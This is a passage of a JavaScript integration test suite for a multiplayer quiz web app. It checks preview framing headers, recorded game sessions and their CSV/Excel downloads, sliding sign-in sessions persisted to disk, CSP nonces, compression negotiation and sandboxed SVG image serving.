    ok(page.includes("label: 'Also switch the quiz title and tagline to this pack\\'s'"), 'admin: load asks each time whether to switch the quiz title');
    ok(page.includes('confirmAction(`Delete ${label}?`'), 'admin: deleting a single question asks first');
  }

  for (const p of listPacks()) { try { fs.unlinkSync(path.join(PACKS_DIR, p.id + '.json')); } catch {} }
  act('questions:reset-defaults');
  await waitMessage(aws, m => m.type === 'admin:questions', 3000).catch(() => null);
  try { aws.close(); } catch {}
}

// ----------------------------------------------------------------------------
// Question preview (framed board / presenter in ?preview=1 mode) + fit
// ----------------------------------------------------------------------------
async function questionPreviewTests() {
  section('Preview: only /host?preview=1 and /present?preview=1 may be framed, same origin only');
  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const host = await loginAs('host', process.env.HOST_TOKEN);
  {
    for (const [p, headers] of [['/host', { Cookie: host.cookie }], ['/present', { Cookie: host.cookie }], ['/admin', { Cookie: admin.cookie }], ['/', {}]]) {
      const r = await request('GET', p, { headers });
      ok(r.headers['x-frame-options'] === 'DENY' && /frame-ancestors 'none'/.test(r.headers['content-security-policy'] || ''), `${p}: still refuses framing`);
    }
    for (const p of ['/host?preview=1', '/present?preview=1']) {
      const r = await request('GET', p, { headers: { Cookie: host.cookie } });
      ok(r.status === 200 && r.headers['x-frame-options'] === 'SAMEORIGIN' && /frame-ancestors 'self'/.test(r.headers['content-security-policy'] || '') && !/frame-ancestors 'none'/.test(r.headers['content-security-policy']), `${p}: framable by the same origin only`);
    }
    const other = await request('GET', '/admin?preview=1', { headers: { Cookie: admin.cookie } });
    ok(other.headers['x-frame-options'] === 'DENY', '/admin?preview=1: the flag only applies to the board and presenter pages');
    const anon = await request('GET', '/host?preview=1');
    ok(anon.status === 302, 'the preview mode still needs a host or admin sign-in');
  }

  section('Preview: pages and markup');
  {
    const hostPage = (await request('GET', '/host', { headers: { Cookie: host.cookie } })).body;
    ok(hostPage.includes("get('preview') === '1'") && hostPage.includes("if (!PREVIEW) connect();") && hostPage.includes("e.data.type !== 'preview:state'") && hostPage.includes("if (e.origin !== location.origin"), 'board: preview mode opens no WebSocket and only takes same-origin messages');
    ok(hostPage.includes('function fitQuestion()') && hostPage.includes('function boardOverflows()') && hostPage.includes('.main.measuring .question-wrap{flex:0 0 auto') && hostPage.includes("wrap.style.setProperty('--fit'") && hostPage.includes('calc(clamp(16px,1.8vw,24px) * var(--fit))'), 'board: shrinks the question block to fit (down to 60%)');
    ok(!hostPage.includes('-webkit-line-clamp:4'), 'board: the lesson is no longer cut to four lines');
    ok(hostPage.includes("type: 'preview:fit'") && hostPage.includes("if (!audioOn || PREVIEW) return;"), 'board: reports the fit to the admin and stays silent in preview');
    const presentPage = (await request('GET', '/present', { headers: { Cookie: host.cookie } })).body;
    ok(presentPage.includes("if (!PREVIEW) connect();") && presentPage.includes("e.data.type !== 'preview:state'"), 'presenter: preview mode');
    const adminPage = (await request('GET', '/admin', { headers: { Cookie: admin.cookie } })).body;
    ok(adminPage.includes('id="previewModal"') && adminPage.includes("board.src = '/host?preview=1'") && adminPage.includes("pres.src = '/present?preview=1'"), 'admin: preview modal frames the real board and presenter pages');
    ok(adminPage.includes('data-action="preview"') && adminPage.includes('id="previewAllBtn"') && adminPage.includes('name="previewPhase"'), 'admin: Preview per question, Preview all, question/reveal toggle');
    ok(adminPage.includes('function fitWarnings(q)') && adminPage.includes('data-field="warn"'), 'admin: fit warnings in the editor');
    ok(adminPage.includes("if (e.origin !== location.origin || !e.data) return;"), 'admin: only same-origin frames can report');
  }
}

// ----------------------------------------------------------------------------
// Session history
// ----------------------------------------------------------------------------
async function sessionHistoryTests() {
  const pause = ms => new Promise(r => setTimeout(r, ms));
  const { SESSIONS_DIR, SESSION_ID_RE, listSessions, readSession } = srv;
  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const aws = await openWs({ cookie: admin.cookie });
  let adminState = null, lastSessions = null;
  aws.on('message', raw => { try { const m = JSON.parse(raw); if (m.type === 'admin:state') adminState = m.state; if (m.type === 'sessions:list') lastSessions = m.sessions; } catch {} });
  aws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(aws, m => m.type === 'admin:init');
  const act = (action, payload) => aws.send(JSON.stringify({ type: 'admin:action', action, payload: payload || {} }));
  const hostAction = (action, payload) => act('game:host-action', { hostAction: action, hostPayload: payload || {} });
  async function until(pred, timeout = 3000) { const t0 = Date.now(); while (Date.now() - t0 < timeout) { if (adminState && pred(adminState)) return adminState; await pause(20); } return null; }
  const reply = types => waitMessage(aws, m => types.includes(m.type), 3000);
  const brandingNow = await (await fetch(`http://127.0.0.1:${getPort()}/branding.json`)).json();
  async function setRecord(on) {
    act('branding:update', { branding: { ...brandingNow, recordSessions: on } });
    await waitMessage(aws, m => m.type === 'branding:saved' || m.type === 'error', 3000).catch(() => null);
  }
  const sockets = [];
  async function join(name, joinCode) {
    const w = await openWs();
    w.send(JSON.stringify({ type: 'player:join', name, email: name.toLowerCase().replace(/\s/g, '') + '@test.example', joinCode }));
    await waitMessage(w, m => m.type === 'player:joined');
    sockets.push(w);
    return w;
  }

  section('Sessions: a game played to the end is recorded');
  {
    ok(validateBranding({}).recordSessions === true && validateBranding({ recordSessions: false }).recordSessions === false, 'recordSessions setting, default on');
    for (const f of (fs.existsSync(SESSIONS_DIR) ? fs.readdirSync(SESSIONS_DIR) : [])) fs.unlinkSync(path.join(SESSIONS_DIR, f));
    await setRecord(true);
    hostAction('reset-game');
    await until(s => s.phase === 'lobby');
    act('questions:update', { main: [
      { q: 'Q1?', options: ['a', 'b', 'c', 'd'], correct: 1, lesson: 'L1', image: 'data:image/png;base64,iVBORw0KGgo=' },
      { q: 'Q2?', options: ['a', 'b', 'c', 'd'], correct: 2, lesson: 'L2' }
    ], bonus: [] });
    await waitMessage(aws, m => m.type === 'admin:questions', 3000);
    hostAction('cancel-lifeline-vote');
    await until(s => s.totalQuestions === 2);
    const joinCode = adminState.joinCode;
    const p1 = await join('Ann', joinCode);
    const p2 = await join('Ben', joinCode);
    await until(s => s.playerCount === 2);
    hostAction('start-game');
    await until(s => s.phase === 'question' && s.questionIndex === 0);
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await until(s => s.answeredCount === 1);
    p2.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await until(s => s.answeredCount === 2);
    hostAction('close-question');
    await until(s => s.phase === 'reveal');
    hostAction('next-question');
    await until(s => s.phase === 'question' && s.questionIndex === 1);
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await until(s => s.answeredCount === 1);
    hostAction('close-question');
    await until(s => s.phase === 'reveal' && s.questionIndex === 1);
    lastSessions = null;
    hostAction('next-question');
    await until(s => s.phase === 'end');
    await pause(150);
    const list = listSessions();
    ok(list.length === 1 && list[0].outcome === 'ended' && list[0].playerCount === 2 && list[0].questionsAsked === 2 && list[0].aliveAtEnd === 1, `one session recorded at the end (${JSON.stringify(list[0] && { outcome: list[0].outcome, playerCount: list[0].playerCount, questionsAsked: list[0].questionsAsked })})`);
    ok(SESSION_ID_RE.test(list[0].id) && fs.existsSync(path.join(SESSIONS_DIR, list[0].id + '.json')), 'the record is a file under DATA_DIR/sessions with a timestamped id');
    ok(lastSessions && lastSessions.length === 1, 'admin pages are sent the new sessions:list');
    const rec = readSession(list[0].id);
    ok(rec.players[0].name === 'Ann' && rec.players[0].answeredScore === 2 && rec.players[0].alive === true && rec.players[1].name === 'Ben' && rec.players[1].alive === false, 'standings: Ann first with 2, Ben out');
    ok(rec.players[0].history.length === 2 && rec.players[0].history[1].answer === 2 && rec.players[1].history[0].answer === 0 && rec.players[1].history[0].correct === false, 'every answer per question is kept');
    ok(rec.questions.main.length === 2 && rec.questions.main[0].q === 'Q1?' && !('image' in rec.questions.main[0]), 'the questions are kept as text only (no image)');
    ok(rec.stats.perQuestion.length === 2 && rec.stats.perQuestion[0].answered === 2 && rec.stats.perQuestion[0].correctCount === 1 && rec.stats.perQuestion[1].asked === 2 && rec.stats.perQuestion[1].answered === 1, 'per-question stats');
    ok(rec.startedAt && rec.endedAt && rec.title.length > 5 && rec.joinCode === joinCode, 'record carries times, a title and the join code');

    // Reset after the end does not record a second time.
    hostAction('reset-game');
    await until(s => s.phase === 'lobby');
    await pause(100);
    ok(listSessions().length === 1, 'reset after the end does not record the same game twice');
  }

  section('Sessions: stopping part-way records an abandoned game; nothing played means no record');
  {
    const joinCode = adminState.joinCode;
    const p1 = await join('Cy', joinCode);
    await until(s => s.playerCount === 1);
    hostAction('start-game');
    await until(s => s.phase === 'question');
    hostAction('return-to-lobby');
    await until(s => s.phase === 'lobby');
    await pause(100);
    ok(listSessions().length === 1, 'back to lobby before any answer closed: nothing to record');
    hostAction('start-game');
    await until(s => s.phase === 'question');
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await until(s => s.answeredCount === 1);
    hostAction('close-question');
    await until(s => s.phase === 'reveal');
    hostAction('return-to-lobby');
    await until(s => s.phase === 'lobby');
    await pause(150);
    let list = listSessions();
    ok(list.length === 2 && list[0].outcome === 'abandoned' && list[0].questionsAsked === 1 && list[0].playerCount === 1, 'back to lobby after a reveal records an abandoned game (newest first)');
    // and again with reset-game mid-question
    hostAction('start-game');
    await until(s => s.phase === 'question');
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await until(s => s.answeredCount === 1);
    hostAction('close-question');
    await until(s => s.phase === 'reveal');
    hostAction('reset-game');
    await until(s => s.phase === 'lobby');
    await pause(150);
    list = listSessions();
    ok(list.length === 3 && list[0].outcome === 'abandoned', 'reset mid-game records an abandoned game too');
  }

  section('Sessions: list, get, rename, downloads, load questions, delete; recording can be switched off');
  {
    act('sessions:list');
    const l = await reply(['sessions:list']);
    ok(l.sessions.length === 3 && l.sessions[0].top && l.sessions[0].top[0].name === 'Cy', 'sessions:list gives summaries with the top players');
    const ended = l.sessions.find(x => x.outcome === 'ended');
    act('sessions:get', { sessionId: ended.id });
    const got = await reply(['sessions:record', 'error']);
    ok(got.type === 'sessions:record' && got.session.id === ended.id && got.session.players.length === 2, 'sessions:get returns the full record');
    act('sessions:rename', { sessionId: ended.id, title: 'October cohort — final' });
    const renamed = await reply(['sessions:list', 'error']);
    ok(renamed.type === 'sessions:list' && renamed.sessions.find(x => x.id === ended.id).title === 'October cohort — final', 'rename');
    const csv = await request('GET', `/sessions/${ended.id}/results.csv`, { headers: { Cookie: admin.cookie } });
    ok(csv.status === 200 && csv.body.includes('"Ann"') && csv.body.includes('WINNER / FINALIST') && csv.body.includes('"Q2 answer"'), 'results CSV from a saved session');
    const xlsx = await request('GET', `/sessions/${ended.id}/results.xlsx`, { headers: { Cookie: admin.cookie } });
    ok(xlsx.status === 200 && xlsx.buffer.slice(0, 2).toString() === 'PK' && /spreadsheetml/.test(xlsx.headers['content-type']), 'results Excel from a saved session');
    const json = await request('GET', `/sessions/${ended.id}.json`, { headers: { Cookie: admin.cookie } });
    ok(json.status === 200 && JSON.parse(json.body).id === ended.id, 'the record itself downloads as JSON');
    ok((await request('GET', `/sessions/${ended.id}/results.csv`)).status === 302 && (await request('GET', '/sessions/20200101-000000-abcdef/results.csv', { headers: { Cookie: admin.cookie } })).status === 404 && (await request('GET', '/sessions/../../x/results.csv', { headers: { Cookie: admin.cookie } })).status !== 200, 'downloads are admin-only, unknown → 404, bad ids refused');

    act('questions:update', { main: [{ q: 'Other?', options: ['a', 'b', 'c', 'd'], correct: 0, lesson: '' }], bonus: [] });
    await waitMessage(aws, m => m.type === 'admin:questions', 3000);
    act('sessions:load-questions', { sessionId: ended.id });
    const loaded = await reply(['sessions:questions-loaded', 'error']);
    ok(loaded.type === 'sessions:questions-loaded' && loaded.mainCount === 2, 'load its questions replaces the bank with the session\'s questions');
    ok(srv.questions.length === 2 && srv.questions[0].q === 'Q1?' && !srv.questions[0].image, 'the bank now holds the recorded (text-only) questions');
    ok(srv.listPacks().some(p => p.auto), 'the replaced bank was snapshotted into the pack library');

    act('sessions:delete', { sessionId: ended.id });
    const afterDelete = await reply(['sessions:list', 'error']);
    ok(afterDelete.type === 'sessions:list' && !afterDelete.sessions.find(x => x.id === ended.id) && !fs.existsSync(path.join(SESSIONS_DIR, ended.id + '.json')), 'delete removes the record');
    act('sessions:delete', { sessionId: 'nope' });
    const bad = await reply(['error', 'sessions:list']);
    ok(bad.type === 'error', 'deleting an unknown or malformed id is an error');

    await setRecord(false);
    const joinCode = adminState.joinCode;
    const p = await join('Di', joinCode);
    await until(s => s.playerCount === 1);
    hostAction('start-game');
    await until(s => s.phase === 'question');
    p.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await until(s => s.answeredCount === 1);
    hostAction('close-question');
    await until(s => s.phase === 'reveal');
    hostAction('return-to-lobby');
    await until(s => s.phase === 'lobby');
    await pause(150);
    ok(listSessions().length === 2, 'with recording off, a stopped game leaves no record');
    await setRecord(brandingNow.recordSessions !== false);
  }

  section('Sessions: admin page markup');
  {
    const page = (await request('GET', '/admin', { headers: { Cookie: admin.cookie } })).body;
    ok(page.includes('data-tab="sessions"') && page.includes('id="sessionsList"') && page.includes('id="brandingRecordSessionsInput"'), 'admin: Sessions tab and the Record sessions setting');
    ok(page.includes("data-act=\"load\"") && page.includes('/results.xlsx" download') && page.includes("adminAction('sessions:get'"), 'admin: per-session downloads, details and load-questions');
  }

  for (const f of (fs.existsSync(SESSIONS_DIR) ? fs.readdirSync(SESSIONS_DIR) : [])) fs.unlinkSync(path.join(SESSIONS_DIR, f));
  for (const p of srv.listPacks()) { try { fs.unlinkSync(path.join(srv.PACKS_DIR, p.id + '.json')); } catch {} }
  hostAction('reset-game');
  await until(s => s.phase === 'lobby');
  act('questions:reset-defaults');
  await waitMessage(aws, m => m.type === 'admin:questions', 3000).catch(() => null);
  sockets.forEach(w => { try { w.close(); } catch {} });
  try { aws.close(); } catch {}
}

// ----------------------------------------------------------------------------
// Sliding, persisted sign-in sessions
// ----------------------------------------------------------------------------
async function slidingSessionTests() {
  const { parseSessionTtlHours, SESSION_TTL_HOURS_DEFAULT, SESSION_RENEW_STEP_MS, AUTH_SESSIONS_PATH, flushAuthSessions, loadAuthSessions, deleteSession } = srv;
  const pause = ms => new Promise(r => setTimeout(r, ms));

  section('Sign-in: a week by default, configurable, sliding');
  {
    ok(SESSION_TTL_HOURS_DEFAULT === 168 && SESSION_TTL_MS === 168 * 3600 * 1000, 'sessions last 7 days by default (were 4 hours)');
    ok(parseSessionTtlHours(undefined) === 168 && parseSessionTtlHours('24') === 24 && parseSessionTtlHours('x') === 168 && parseSessionTtlHours(0) === 168 && parseSessionTtlHours(100000) === 24 * 365 && parseSessionTtlHours('2.6') === 3, 'SESSION_TTL_HOURS parsing: default, number, junk, zero, cap, rounding');
    ok(SESSION_RENEW_STEP_MS === Math.max(60000, Math.floor(SESSION_TTL_MS / 24)), 'renewal happens at most once per 1/24 of the length');
    const sid = createSession('host', '10.0.0.9');
    const s = getSession(sid);
    ok(s && s.id === sid && s.expiresAt > Date.now() + SESSION_TTL_MS - 2000, 'a new session expires a full TTL from now');
    const fresh = getSession(sid);
    ok(!fresh.cookieRefreshDue, 'reading a fresh session does not renew it (nothing to gain yet)');
    s.expiresAt = Date.now() + 5000; // nearly out
    const renewed = getSession(sid);
    ok(renewed.expiresAt > Date.now() + SESSION_TTL_MS - 2000 && renewed.cookieRefreshDue === true, 'reading a session that has aged slides its expiry out again and flags a cookie refresh');
    const untouched = getSession(sid, { touch: false });
    untouched.expiresAt = Date.now() + 5000;
    getSession(sid, { touch: false });
    ok(getSession(sid, { touch: false }).expiresAt < Date.now() + 6000, 'touch:false reads without sliding');
    deleteSession(sid);
  }

  section('Sign-in: the cookie slides with the session; WebSocket activity counts');
  {
    const host = await loginAs('host', process.env.HOST_TOKEN);
    const sid = host.cookie.split('=')[1].split('.')[0];
    const s = getSession(sid, { touch: false });
    ok(!!s, 'login created the session');
    s.expiresAt = Date.now() + 5000; s.cookieRefreshDue = false;
    const r = await request('GET', '/host', { headers: { Cookie: host.cookie } });
    const setCookie = (r.setCookie || []).find(c => c.startsWith('omegaquiz_sess='));
    ok(r.status === 200 && setCookie && new RegExp('Max-Age=' + Math.floor(SESSION_TTL_MS / 1000)).test(setCookie) && setCookie.includes(sid), 'a page load on an aged session re-sends the cookie with a full Max-Age');
    ok(getSession(sid, { touch: false }).expiresAt > Date.now() + SESSION_TTL_MS - 2000, 'and the server-side expiry slid');
    const r2 = await request('GET', '/host', { headers: { Cookie: host.cookie } });
    ok(!(r2.setCookie || []).some(c => c.startsWith('omegaquiz_sess=')), 'the very next load sends no cookie (nothing changed)');

    const ws = await openWs({ cookie: host.cookie });
    ws.send(JSON.stringify({ type: 'host:hello' }));
    await waitMessage(ws, m => m.type === 'host:state', 2000);
    getSession(sid, { touch: false }).expiresAt = Date.now() + 5000;
    ws.send(JSON.stringify({ type: 'host:action', action: 'cancel-lifeline-vote' }));
    await pause(100);
    ok(getSession(sid, { touch: false }).expiresAt > Date.now() + SESSION_TTL_MS - 2000, 'a WebSocket message slides the session too');
    try { ws.close(); } catch {}

    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const aws = await openWs({ cookie: admin.cookie });
    aws.send(JSON.stringify({ type: 'admin:hello' }));
    const init = await waitMessage(aws, m => m.type === 'admin:init', 2000);
    ok(init.session && init.session.role === 'admin' && init.session.ttlMs === SESSION_TTL_MS && init.session.expiresAt > Date.now(), 'admin:init carries the session expiry for the Settings tab');
    try { aws.close(); } catch {}
    const page = (await request('GET', '/admin', { headers: { Cookie: admin.cookie } })).body;
    ok(page.includes('id="sessionInfo"') && page.includes('action="/auth/logout"') && page.includes('function renderSessionInfo('), 'admin: Sign-in & keys shows the sign-in and has Sign out');
  }

  section('Sign-in: sessions survive a restart (auth-sessions.json)');
  {
    const sid = createSession('admin', '10.0.0.10');
    flushAuthSessions();
    ok(fs.existsSync(AUTH_SESSIONS_PATH), 'auth-sessions.json is written');
    ok((fs.statSync(AUTH_SESSIONS_PATH).mode & 0o777) === 0o600, 'auth-sessions.json is mode 0600');
    const raw = JSON.parse(fs.readFileSync(AUTH_SESSIONS_PATH, 'utf8'));
    ok(raw.sessions && raw.sessions[sid] && raw.sessions[sid].role === 'admin' && !('cookieRefreshDue' in raw.sessions[sid]), 'the file holds the session by id with its role and expiry');
    // Simulate a restart: drop it from memory, then load the file back.
    srv.deleteSession(sid);
    ok(getSession(sid, { touch: false }) === null, 'gone from memory');
    const n = loadAuthSessions();
    ok(n >= 1 && getSession(sid, { touch: false }) && getSession(sid, { touch: false }).role === 'admin', 'loadAuthSessions restores it from disk');
    // Expired entries are not restored.
    raw.sessions[sid].expiresAt = Date.now() - 1000;
    raw.sessions['zz'] = { role: 'admin', expiresAt: Date.now() + 99999 };
    fs.writeFileSync(AUTH_SESSIONS_PATH, JSON.stringify(raw));
    srv.deleteSession(sid);
    loadAuthSessions();
    ok(getSession(sid, { touch: false }) === null && getSession('zz', { touch: false }) === null, 'expired or malformed entries are ignored on load');
    flushAuthSessions();
  }
}

async function perfRegressionTests() {
  section('Perf Phase 1: CSP nonces on Express path variants, socket untracking, branding ETag/lite, encoding q=0');
  {
    const { cookie: adminCookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    // 1. Path variants (trailing slash, uppercase) must still carry a per-response CSP nonce and framability header.
    for (const urlPath of ['/auth/login/', '/AUTH/LOGIN', '/host/', '/HOST/', '/admin/', '/Present/']) {
      const r = await request('GET', urlPath, { headers: { Cookie: adminCookie } });
      const csp = r.headers['content-security-policy'] || '';
      const m = csp.match(/'nonce-([A-Za-z0-9+/=]+)'/);
      ok(r.status === 200 && !!m, `${urlPath} returns 200 with CSP nonce`);
      ok(m && r.body.includes(`nonce="${m[1]}"`), `${urlPath} HTML script tag matches CSP nonce`);
    }
    const prevHost = await request('GET', '/HOST/?preview=1', { headers: { Cookie: adminCookie } });
    ok(prevHost.status === 200 && prevHost.headers['x-frame-options'] === 'SAMEORIGIN' && /frame-ancestors 'self'/.test(prevHost.headers['content-security-policy'] || ''), '/HOST/?preview=1 honours framable header');

    // 2. Accept-Encoding q=0 must not compress.
    const noEnc = await request('GET', '/', { headers: { 'Accept-Encoding': 'br;q=0, gzip;q=0' } });
    ok(!noEnc.headers['content-encoding'], 'Accept-Encoding: br;q=0, gzip;q=0 sends uncompressed body');
    const gzEnc = await request('GET', '/', { headers: { 'Accept-Encoding': 'gzip' } });
    ok(gzEnc.headers['content-encoding'] === 'gzip', 'Accept-Encoding: gzip sends gzip body');

    // 3. /branding.json?lite=1 omits logoDataUri and supports weak ETag / 304.
    const tinyPng = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
    const adminWs = await openWs({ cookie: adminCookie });
    adminWs.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(adminWs, m => m.type === 'admin:init');
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { logoDataUri: tinyPng } } }));
    await waitMessage(adminWs, m => m.type === 'branding:saved');

    const fullR = await request('GET', '/branding.json');
    const liteR = await request('GET', '/branding.json?lite=1');
    ok(JSON.parse(fullR.body).logoDataUri === tinyPng, '/branding.json includes logoDataUri');
    ok(JSON.parse(liteR.body).logoDataUri === '', '/branding.json?lite=1 omits logoDataUri');
    ok(typeof liteR.headers.etag === 'string' && liteR.headers.etag.startsWith('W/"'), '/branding.json returns a weak ETag');
    const notMod = await request('GET', '/branding.json?lite=1', { headers: { 'If-None-Match': `"other", ${liteR.headers.etag}` } });
    ok(notMod.status === 304, '/branding.json returns 304 when If-None-Match matches');

    // Restore empty logo so later tests see clean state.
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { logoDataUri: '' } } }));
    await waitMessage(adminWs, m => m.type === 'branding:saved');

    // 4. Signed-in admin socket that joins as a player is untracked from adminSockets (stops getting admin:state).
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'reset-game' } }));
    const lobby = await waitMessage(adminWs, m => m.type === 'admin:state' && m.state.phase === 'lobby');
    const adminAsPlayer = await openWs({ cookie: adminCookie });
    let leakedAdminAfterJoin = false;
    let joined = false;
    adminAsPlayer.on('message', raw => {
      try {
        const m = JSON.parse(raw);
        if (m.type === 'player:joined') joined = true;
        else if (joined && m.type === 'admin:state') leakedAdminAfterJoin = true;
      } catch {}
    });
    adminAsPlayer.send(JSON.stringify({ type: 'player:join', name: 'AdminPhone', email: 'adminphone@example.com', joinCode: lobby.state.joinCode }));
    await new Promise(r => setTimeout(r, 150));
    // Trigger another player join to provoke a dashboard broadcast.
    const other = await openWs();
    other.send(JSON.stringify({ type: 'player:join', name: 'OtherPhone', email: 'otherphone@example.com', joinCode: lobby.state.joinCode }));
    await new Promise(r => setTimeout(r, 150));
    ok(joined && !leakedAdminAfterJoin, 'admin-cookie socket that joins as a player stops receiving admin:state');

    // 5. Host-role socket on /present does not receive duplicate host:state.
    const { cookie: hostCookie } = await loginAs('host', process.env.HOST_TOKEN);
    const presWs = await openWs({ cookie: hostCookie });
    let presGotHostState = false;
    let presGotPresentState = false;
    presWs.on('message', raw => {
      try {
        const m = JSON.parse(raw);
        if (m.type === 'present:state') presGotPresentState = true;
        if (m.type === 'host:state') presGotHostState = true;
      } catch {}
    });
    presWs.send(JSON.stringify({ type: 'present:hello' }));
    await new Promise(r => setTimeout(r, 100));
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'reset-game' } }));
    await new Promise(r => setTimeout(r, 150));
    ok(presGotPresentState && !presGotHostState, '/present socket signed in as host receives present:state without duplicate host:state');

    try { other.close(); adminAsPlayer.close(); presWs.close(); adminWs.close(); } catch {}
  }

  section('Perf Phase 3: /media/q/:hash question images + SVG sandbox CSP + stat-cached packs/sessions');
  {
    const zlib = require('zlib');
    const { cookie: adminCookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    const { cookie: hostCookie } = await loginAs('host', process.env.HOST_TOKEN);
    const adminWs = await openWs({ cookie: adminCookie });
    adminWs.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(adminWs, m => m.type === 'admin:init');

    const svgBytes = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><rect width="10" height="10"/></svg>', 'utf8');
    const svgUri = 'data:image/svg+xml;base64,' + svgBytes.toString('base64');
    const pngBase64 = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
    const pngBytes = Buffer.from(pngBase64, 'base64');
    const pngUri = 'data:image/png;base64,' + pngBase64;
    adminWs.send(JSON.stringify({
      type: 'admin:action',
      action: 'questions:update',
      payload: {
        main: [
          { q: 'Inspect the icon', options: ['A', 'B', 'C', 'D'], correct: 0, lesson: 'Lesson 1', image: svgUri, imageAlt: 'Icon' },
          { q: 'Inspect the pixel', options: ['A', 'B', 'C', 'D'], correct: 1, lesson: 'Lesson 2', image: pngUri, imageAlt: 'Pixel' }
        ],
        bonus: []
      }
    }));
    const qMsg = await waitMessage(adminWs, m => m.type === 'admin:questions');
    ok(qMsg.questions[0].image === svgUri && qMsg.questions[1].image === pngUri, 'admin:questions keeps the original data URIs for editing/export');
    const onDiskBank = JSON.parse(fs.readFileSync(QUESTIONS_PATH, 'utf8'));
    ok(onDiskBank.main[0].image === svgUri && onDiskBank.main[1].image === pngUri, 'on-disk questions.json retains the original data URIs');

    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'reset-game' } }));
    const lobby = await waitMessage(adminWs, m => m.type === 'admin:state' && m.state.phase === 'lobby');
    const hostWs = await openWs({ cookie: hostCookie });
    hostWs.send(JSON.stringify({ type: 'host:hello' }));
    await waitMessage(hostWs, m => m.type === 'host:state' && m.state.phase === 'lobby');
    const presWs = await openWs({ cookie: hostCookie });
    presWs.send(JSON.stringify({ type: 'present:hello' }));
    await waitMessage(presWs, m => m.type === 'present:state' && m.state.phase === 'lobby');

    const pWs = await openWs();
    pWs.send(JSON.stringify({ type: 'player:join', name: 'MediaTest', email: 'mediatest@example.com', joinCode: lobby.state.joinCode }));
    await waitMessage(pWs, m => m.type === 'player:joined');

    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'start-game' } }));
    const [hostQ, presQ, playerQ] = await Promise.all([
      waitMessage(hostWs, m => m.type === 'host:state' && m.state.phase === 'question'),
      waitMessage(presWs, m => m.type === 'present:state' && m.state.phase === 'question'),
      waitMessage(pWs, m => m.type === 'player:state' && m.state.phase === 'question')
    ]);
    const mediaUrl = playerQ.state.question && playerQ.state.question.image;
    ok(typeof mediaUrl === 'string' && /^\/media\/q\/[a-f0-9]{32}$/.test(mediaUrl), 'player:state serves /media/q/<hash> instead of raw base64', mediaUrl);
    ok(hostQ.state.currentQuestion && hostQ.state.currentQuestion.image === mediaUrl, 'host:state serves matching /media/q/<hash>');
    ok(presQ.state.currentQuestion && presQ.state.currentQuestion.image === mediaUrl, 'present:state serves matching /media/q/<hash>');

    const rImg = await request('GET', mediaUrl);
    ok(rImg.status === 200 && rImg.headers['content-type'].startsWith('image/svg+xml'), 'GET /media/q/:hash returns 200 with image/svg+xml MIME');
    ok(rImg.body === svgBytes.toString('utf8'), 'GET /media/q/:hash returns decoded SVG bytes');
    ok(/immutable/.test(rImg.headers['cache-control'] || ''), 'GET /media/q/:hash sets immutable Cache-Control');
    ok(rImg.headers['x-content-type-options'] === 'nosniff', 'GET /media/q/:hash sets X-Content-Type-Options: nosniff');
    ok(rImg.headers['cross-origin-resource-policy'] === 'same-origin', 'GET /media/q/:hash sets Cross-Origin-Resource-Policy: same-origin');
    ok(rImg.headers['content-security-policy'] === "default-src 'none'; sandbox; style-src 'unsafe-inline'; frame-ancestors 'none'", 'GET /media/q/:hash sets exact sandboxed CSP');
    const r304 = await request('GET', mediaUrl, { headers: { 'If-None-Match': rImg.headers.etag } });
    ok(r304.status === 304 && /accept-encoding/i.test(r304.headers.vary || ''), 'GET /media/q/:hash returns 304 with Vary: Accept-Encoding on matching ETag');

    // SVG gzip negotiation: gzip, gzip;q=0.5, gzip;q=0, br-only.
    const rSvgGz = await request('GET', mediaUrl, { headers: { 'Accept-Encoding': 'gzip' } });
    ok(rSvgGz.status === 200 && rSvgGz.headers['content-encoding'] === 'gzip' && zlib.gunzipSync(rSvgGz.buffer).equals(svgBytes), 'SVG /media/q/:hash negotiates gzip and decompresses to exact bytes');
    const rSvgQ05 = await request('GET', mediaUrl, { headers: { 'Accept-Encoding': 'gzip;q=0.5' } });
    ok(rSvgQ05.status === 200 && rSvgQ05.headers['content-encoding'] === 'gzip', 'SVG /media/q/:hash honours gzip;q=0.5 (does not misread as q=0)');
    const rSvgQ0 = await request('GET', mediaUrl, { headers: { 'Accept-Encoding': 'gzip;q=0' } });
    ok(rSvgQ0.status === 200 && !rSvgQ0.headers['content-encoding'] && rSvgQ0.body === svgBytes.toString('utf8'), 'SVG /media/q/:hash serves identity when gzip;q=0');
    const rSvgBr = await request('GET', mediaUrl, { headers: { 'Accept-Encoding': 'br' } });
    ok(rSvgBr.status === 200 && !rSvgBr.headers['content-encoding'] && rSvgBr.body === svgBytes.toString('utf8'), 'SVG /media/q/:hash serves identity when only br is accepted');

    // Advance to Q2 to verify PNG binary round-trip (no gzip on already-compressed PNG).
    adminWs.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: 'close-question' } }));
